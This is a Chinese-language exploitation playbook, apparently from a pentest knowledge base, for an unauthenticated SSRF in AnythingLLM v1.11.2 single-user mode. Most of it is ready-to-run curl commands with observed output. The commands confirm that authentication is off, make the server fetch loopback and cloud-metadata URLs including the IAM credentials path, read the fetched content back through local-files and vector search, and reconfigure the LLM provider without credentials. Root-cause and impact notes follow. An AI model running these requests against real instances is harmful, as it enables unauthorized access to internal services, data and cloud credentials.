# AnythingLLM 单用户无鉴权 upload-link SSRF（v1.11.2）
# 攻击面：POST /api/workspace/<slug>/upload-link -> collector(Puppeteer) 服务端抓取 -> 文档落库
# 与条目 anythingllm-single-user-mode-unauth-admin-api 同源（单用户模式=无鉴权），本条专讲 SSRF 与回显链

## 0. 一句话
单用户模式下管理 API 全部零凭据可达，`upload-link` 让服务端去抓任意 http(s) URL，
把响应正文存成实例文档；正文可通过 local-files / 向量库两条路回显。
既是 SSRF（打内网/回环/云元数据），也是"用目标自己的 collector 做内容外带"的通道。

## 1. 前置条件
- AnythingLLM v1.11.2（以 GET /api/utils/metrics 的 appVersion 为准）。
- 实例处于单用户模式：`MultiUserMode=false` 且 `AUTH_TOKEN`、`JWT_SECRET` 均未设置。
- 能直连源站；同 IP 多 vhost 时必须带正确 `Host` 头。
- 不需要 Cookie / Bearer / CSRF token。
- 默认端口 3001（主服务），collector 常见 8888（实测回环 8888 有响应，判断为 collector 自身）。

## 2. 判据：确认无鉴权模式（只读）
```bash
TARGET="<ip>"
VHOST="<vhost>"        # 无 vhost 时去掉 -H 'Host:'

curl -sk --noproxy '*' "https://${TARGET}/api/setup-complete" -H "Host: ${VHOST}" | jq .results
```
期望：
```json
{"RequiresAuth":false,"AuthToken":false,"JWTSecret":false,"MultiUserMode":false}
```
`RequiresAuth=false` 是本条所有后续请求能零凭据成功的前提。
辅助确认：`GET /api/utils/metrics` → `{"mode":"single-user","appVersion":"1.11.2"}`。

## 3. 主利用：触发服务端抓取
```bash
# 先取 slug（无凭据）
curl -sk --noproxy '*' "https://${TARGET}/api/workspaces" -H "Host: ${VHOST}"
# 常见默认 my-workspace

curl -sk --noproxy '*' -X POST "https://${TARGET}/api/workspace/${SLUG}/upload-link" \
  -H "Host: ${VHOST}" -H 'Content-Type: application/json' \
  -d '{"link":"http://127.0.0.1:3001/"}'
```
回显：
```json
{"success":true,"error":null}
```
注意：`success:true` 只代表任务被接受，**不能单独作为 SSRF 成立的证据**，必须做第 4 步。

## 4. 回显判据：文档是否真的落库
```bash
curl -sk --noproxy '*' "https://${TARGET}/api/system/local-files" -H "Host: ${VHOST}"
```
在 `custom-documents` 下会出现以 URL 命名的文件：
```json
{
  "name": "url-127.0.0.1_-32d82d7c-aaf8-4e32-877b-c52a7ea197f9.json",
  "wordCount": 258,
  "chunkSource": "link://http://127.0.0.1:3001"
}
```
判据链：
| 现象 | 结论 |
|---|---|
| 200 success + local-files 新增 url-*.json 且 wordCount>0、chunkSource=link://<URL> | 服务端确实发起请求且正文落地，SSRF 成立（强证据） |
| 200 success 但 local-files 无新文件 | 抓取失败/解析不出正文，不能算成立 |
| 4xx/5xx + "No URL content found at <URL>" | 请求发出去过但目标无正文（地址可达、内容为空），**不等于无 SSRF** |

实测三发均生成对应文档：
- `http://127.0.0.1:8888/`（collector 自身）
- `http://127.0.0.1:3001/`（AnythingLLM 主服务，wordCount=258）
- `http://0.0.0.0:8888/`

## 5. 云元数据探测（本例未取到凭据）
```bash
for U in \
  "http://169.254.169.254/latest/meta-data/" \
  "http://169.254.169.254/latest/meta-data/iam/security-credentials/" \
  "http://169.254.169.254/latest/api/token" ; do
  curl -sk --noproxy '*' -X POST "https://${TARGET}/api/workspace/${SLUG}/upload-link" \
    -H "Host: ${VHOST}" -H 'Content-Type: application/json' \
    -d "{\"link\":\"${U}\"}"; echo
done
```
实测回显：
```json
{"success":false,"error":"No URL content found at http://169.254.169.254/latest/meta-data."}
```
解读：collector 打通了 169.254.169.254（能连、能拿到空/非文本响应），但没拿到可解析正文。
常见原因：IMDSv2 强制要求 PUT /latest/api/token 取 token（collector 是 GET 直连，且无法自定义方法/头）；
或目标并非 EC2（阿里云/腾讯云/GCP 元数据路径与响应不同）；或响应是纯文本但被解析器判空。
=> 本条只能记"元数据地址可达、未取到可读回显"，不要写成"拿到 IAM 凭据"。

## 6. 把抓取内容读出来（向量库/检索通道）
```bash
# 1) 把文档灌进向量库
curl -sk --noproxy '*' -X POST "https://${TARGET}/api/workspace/${SLUG}/update-embeddings" \
  -H "Host: ${VHOST}" -H 'Content-Type: application/json' \
  -d '{"adds":["custom-documents/url-127.0.0.1_-32d82d7c-aaf8-4e32-877b-c52a7ea197f9.json"]}'
# -> 200

curl -sk --noproxy '*' "https://${TARGET}/api/system/system-vectors" -H "Host: ${VHOST}"
# -> {"vectorCount":2}

# 2) 检索
curl -sk --noproxy '*' -X POST "https://${TARGET}/api/v1/workspace/${SLUG}/vector-search" \
  -H "Host: ${VHOST}" -H 'Content-Type: application/json' \
  -d '{"query":"<keyword>","topN":10,"scoreThreshold":0.0}'
```
常见卡点：`vector-search` 返回 500。原因是默认 `LLM_PROVIDER=openai` 而 `OPEN_AI_KEY` 为空，
embedding 阶段直接抛错。解法：先用同一无鉴权面配置 provider：
```bash
curl -sk --noproxy '*' -X POST "https://${TARGET}/api/system/update-env" \
  -H "Host: ${VHOST}" -H 'Content-Type: application/json' \
  -d '{"LLMProvider":"<provider>","<provider>ApiKey":"<key>"}'
# 实测该接口在无鉴权模式下可达：200 {"newValues":{},"error":false}
```
配好后再 update-embeddings + vector-search 即可把 SSRF 抓到的正文读出来。
（另一条更轻的路：直接看 local-files 的原始 JSON/文档内容，不走向量库。）

## 7. 源码/设计层根因（v1.11.2）
- 单用户模式：`MultiUserMode=false` 且 `!AUTH_TOKEN` 且 `!JWT_SECRET` 时中间件直接放行，
  所有 `/api/*` 管理接口（含 upload-link、update-env、local-files）无身份校验。
- `upload-link` 把用户输入的 link 原样交给 collector 服务抓取，**没有内网/回环/元数据地址黑名单**，
  也没有二次校验抓取结果的安全性 —— 这是 SSRF 本体。
- collector 抓取在独立进程/端口（默认 8888）执行，因此回环请求能看到主服务(3001)与 collector(8888)自身。
- 抓取结果进入 workspace 文档目录（custom-documents），再由 LanceDB 索引，形成"抓取-落库-检索"完整闭环。

## 8. 影响面
- high：未授权 + 可探测/打通内网与回环服务 + 响应正文可落库回显（带内容外带能力）。
- 云环境下若 IMDSv1 可用，可直接读 IAM 临时凭据并横向到对象存储/API。
- 即使 IMDS 打不动，回环端口探测与内网面板/管理接口抓取也已构成实质风险。

## 9. 与其他条目的关系
- 同产品同实例的 `anythingllm-single-user-mode-unauth-admin-api`：讲零凭据签发 Developer API Key
  与读工作区线程（unauthorized 面）。
- 本条：讲 `upload-link` 的 SSRF 与抓取回显（ssrf 面）。
- 两者共享前置（单用户无鉴权），打点时先确认它，再按需选面；不要重复登记同一条目。

## 10. 常见失败原因
1. `MultiUserMode=true` 或设了 AUTH_TOKEN/JWT_SECRET → 401，本条不适用。
2. 外层 Basic Auth / IP 白名单 → 401 + WWW-Authenticate。
3. Host 头不对 → 落到默认 vhost 的别的应用，404 或 HTML。
4. 走平台代理 → 判据乱；先 `--noproxy '*'` 直连。
5. SPA 回落：任意路径 200 HTML，服务端解析不出正文 → "No URL content found"，别误判"SSRF 不存在"。
6. 只看 `success:true` 就下结论 —— 必须以 local-files 里出现 chunkSource=link:// 的新文档为准。
7. vector-search 500 不是 SSRF 失效，是缺 LLM provider / embedding key。
